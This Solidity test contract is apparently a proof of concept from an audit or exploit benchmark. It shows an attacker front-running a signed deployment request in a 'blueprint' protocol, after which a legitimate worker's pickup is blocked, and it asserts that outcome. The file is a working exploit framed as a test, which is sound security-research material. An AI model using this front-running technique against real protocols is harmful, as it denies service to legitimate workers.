// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L04_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xBEEF);
    address internal constant ATTACKER = address(0xCAFE);

    function _signedRequest(bytes32 _projectId, string memory _proposal, string memory _url)
        internal
        returns (bytes32 requestID)
    {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(_projectId, _proposal, _url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(_projectId, _proposal, _url, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address signer = vm.addr(0xA11CE);
        _victim(signer);
        _victim(WORKER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        string memory proposal = "base64ProposalData";
        string memory url = "https://server.example";

        bytes32 reqA = _signedRequest(projectA, proposal, url);
        bytes32 reqB = _signedRequest(projectB, proposal, url);

        bytes memory dataA = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectA, reqA
        );
        bytes memory dataB = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", projectB, reqB
        );

        // Probe before: legitimate worker picks up open request A
        vm.prank(WORKER);
        (bool okBefore, ) = _probe("pickup", address(blueprint), dataA);
        assertTrue(okBefore, "legit pickup before failed");

        // Attacker front-runs and picks up open request B
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, reqB);

        // Probe after: legitimate worker tries fresh request B, now blocked
        vm.prank(WORKER);
        (bool okAfter, ) = _probe("pickup", address(blueprint), dataB);
        assertFalse(okAfter, "legit pickup after should be blocked");
    }
}
